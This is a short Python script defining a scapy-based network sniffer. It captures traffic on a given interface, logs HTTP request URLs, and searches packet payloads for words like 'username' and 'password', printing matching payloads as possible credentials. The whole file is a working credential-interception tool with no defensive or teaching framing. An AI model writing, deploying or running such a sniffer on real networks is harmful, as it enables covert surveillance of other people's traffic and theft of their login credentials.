import scapy.all as scapy
from scapy.layers import http


class NetworkSniffer:
    def __init__(self, interface):
        self.interface = interface

    def sniff(self):

        scapy.sniff(iface=self.interface, store=False, prn=self.process_packet)

    def process_packet(self, packet):
        if packet.haslayer(http.HTTPRequest):
            url = packet[http.HTTPRequest].Host + packet[http.HTTPRequest].Path
            print(f"[+] HTTP Request: {url.decode()}")

            if packet.haslayer(scapy.Raw):
                load = packet[scapy.Raw].load.decode(errors="ignore")
                keywords = ["username", "user", "password", "pass", "login"]
                for key in keywords:
                    if key in load:
                        print(f"\n\n[***] Possible Credentials: {load}\n\n")
                        break